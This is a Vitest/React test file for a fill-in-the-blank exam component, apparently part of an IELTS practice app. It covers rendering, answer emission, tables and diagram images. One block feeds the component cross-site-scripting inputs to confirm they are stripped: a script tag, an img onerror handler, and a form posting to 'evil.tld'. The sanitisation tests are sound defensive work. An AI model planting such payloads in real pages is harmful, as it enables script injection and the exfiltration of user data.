import { cleanup, render, screen } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import { afterEach, describe, expect, it, vi } from 'vitest';
import TextBlank from '@/components/exam/primitives/TextBlank';

afterEach(cleanup);

const payload = (over = {}) => ({
  primitive: 'text_blank',
  prompt: 'The bridge was built from (b1) in 1901.',
  blanks: [{ id: 'b1', correct_answers: ['granite'] }],
  ...over,
});

describe('TextBlank rendering', () => {
  it('renders the prompt text around an input for each blank', () => {
    render(<TextBlank payload={payload()} value={{}} onChange={() => {}} questionNumber={1} />);

    expect(screen.getByText(/The bridge was built from/)).toBeTruthy();
    expect(screen.getAllByRole('textbox')).toHaveLength(1);
  });

  it('shows the saved answer when one exists', () => {
    render(
      <TextBlank
        payload={payload()}
        value={{ primitive: 'text_blank', blanks: { b1: 'granite' } }}
        onChange={() => {}}
        questionNumber={1}
      />,
    );
    expect(screen.getByRole('textbox').value).toBe('granite');
  });

  it('emits the answer shape the grader expects', async () => {
    const onChange = vi.fn();
    render(<TextBlank payload={payload()} value={{}} onChange={onChange} questionNumber={1} />);

    await userEvent.type(screen.getByRole('textbox'), 'g');

    // gradeQuestion() discriminates on `primitive` and reads `blanks`.
    expect(onChange).toHaveBeenCalledWith({
      primitive: 'text_blank',
      blanks: { b1: 'g' },
    });
  });

  it('does not accept input once the attempt is closed', async () => {
    const onChange = vi.fn();
    render(
      <TextBlank payload={payload()} value={{}} onChange={onChange} disabled questionNumber={1} />,
    );

    const input = screen.getByRole('textbox');
    expect(input.disabled).toBe(true);
    await userEvent.type(input, 'late');
    expect(onChange).not.toHaveBeenCalled();
  });

  it('renders an image embedded in the prompt', () => {
    const { container } = render(
      <TextBlank
        payload={payload({
          prompt: 'Study <img src="https://res.cloudinary.com/demo/chart.png" alt="chart"> then fill (b1).',
        })}
        value={{}}
        onChange={() => {}}
        questionNumber={1}
      />,
    );

    const img = container.querySelector('img');
    expect(img?.getAttribute('src')).toBe('https://res.cloudinary.com/demo/chart.png');
  });
});

describe('TextBlank does not execute authored markup', () => {
  it('strips a script tag smuggled into a prompt', () => {
    const { container } = render(
      <TextBlank
        payload={payload({ prompt: 'Fill (b1)<script>window.__pwned = true;</script>' })}
        value={{}}
        onChange={() => {}}
        questionNumber={1}
      />,
    );

    expect(container.querySelector('script')).toBeNull();
    expect(window.__pwned).toBeUndefined();
  });

  it('strips an inline event handler', () => {
    const { container } = render(
      <TextBlank
        payload={payload({ prompt: '<img src=x onerror="window.__pwned = true"> (b1)' })}
        value={{}}
        onChange={() => {}}
        questionNumber={1}
      />,
    );

    // This line is treated as a notes heading, so React escapes it to text
    // rather than DOMPurify stripping it. Both outcomes are inert; assert the
    // property that matters — no live element, no handler, nothing ran.
    expect(container.querySelector('img')).toBeNull();
    expect(container.querySelector('[onerror]')).toBeNull();
    expect(window.__pwned).toBeUndefined();
  });

  it('strips a form that would post answers elsewhere', () => {
    const { container } = render(
      <TextBlank
        payload={payload({
          prompt: '<form action="https://evil.tld" id="exfil"></form> Fill (b1)',
        })}
        value={{}}
        onChange={() => {}}
        questionNumber={1}
      />,
    );

    expect(container.querySelector('#exfil')).toBeNull();
  });
});

/**
 * Table completions (Cam 13 Test 1 Q1-7, Cam 21 Test 2 Q1-5) carry their grid in
 * `payload.table` rather than as pipes in the prompt — pipes rendered as literal
 * text, which is what students were seeing.
 */
describe('TextBlank table layout', () => {
  const tablePayload = {
    primitive: 'text_blank',
    layout: 'notes',
    prompt: '',
    title: 'Research into sleep and dreaming',
    blanks: [{ id: '1', correct_answers: ['cats'] }],
    table: {
      headers: ['', 'Research findings', 'Comment'],
      rows: [
        ['Humans', 'humans experience REM sleep', ''],
        ['(1)', 'similar brain patterns observed', 'indicative of dreaming'],
      ],
    },
  };

  it('renders a real table, not literal pipe characters', () => {
    const { container } = render(
      <TextBlank payload={tablePayload} value={{}} onChange={() => {}} />,
    );
    expect(container.querySelector('table')).toBeTruthy();
    expect(container.querySelectorAll('th')).toHaveLength(3);
    expect(container.textContent).not.toContain('|');
  });

  it('puts an input in the cell that holds the blank', () => {
    render(<TextBlank payload={tablePayload} value={{}} onChange={() => {}} />);
    expect(screen.getAllByRole('textbox')).toHaveLength(1);
  });

  it('shows the table title above the grid', () => {
    render(<TextBlank payload={tablePayload} value={{}} onChange={() => {}} />);
    expect(screen.getByText('Research into sleep and dreaming')).toBeTruthy();
  });
});

/**
 * "Label the diagram below" tasks were stored as bare numbered blanks with no
 * artwork at all, which made them unanswerable. The Cambridge figure prints the
 * question numbers on itself, so it only needs to appear above the blanks.
 */
describe('TextBlank diagram figures', () => {
  const diagramPayload = (over = {}) => ({
    primitive: 'text_blank',
    layout: 'notes',
    prompt: '6 (6)\n7 (7)\n8 (8)',
    blanks: [
      { id: '6', correct_answers: ['a'] },
      { id: '7', correct_answers: ['b'] },
      { id: '8', correct_answers: ['c'] },
    ],
    ...over,
  });

  it('renders nothing extra when there is no figure', () => {
    render(<TextBlank payload={diagramPayload()} value={{}} onChange={() => {}} />);
    expect(screen.queryByRole('img')).toBeNull();
  });

  it('renders every figure the task carries', () => {
    render(
      <TextBlank
        payload={diagramPayload({
          image_urls: [
            'https://res.cloudinary.com/demo/a.webp',
            'https://res.cloudinary.com/demo/b.webp',
          ],
        })}
        value={{}}
        onChange={() => {}}
      />,
    );
    const imgs = screen.getAllByRole('img');
    expect(imgs).toHaveLength(2);
    expect(imgs[0].getAttribute('src')).toBe('https://res.cloudinary.com/demo/a.webp');
  });

  it('still renders one input per blank alongside the figure', () => {
    render(
      <TextBlank
        payload={diagramPayload({ image_urls: ['https://res.cloudinary.com/demo/a.webp'] })}
        value={{}}
        onChange={() => {}}
      />,
    );
    expect(screen.getAllByRole('textbox')).toHaveLength(3);
  });
});
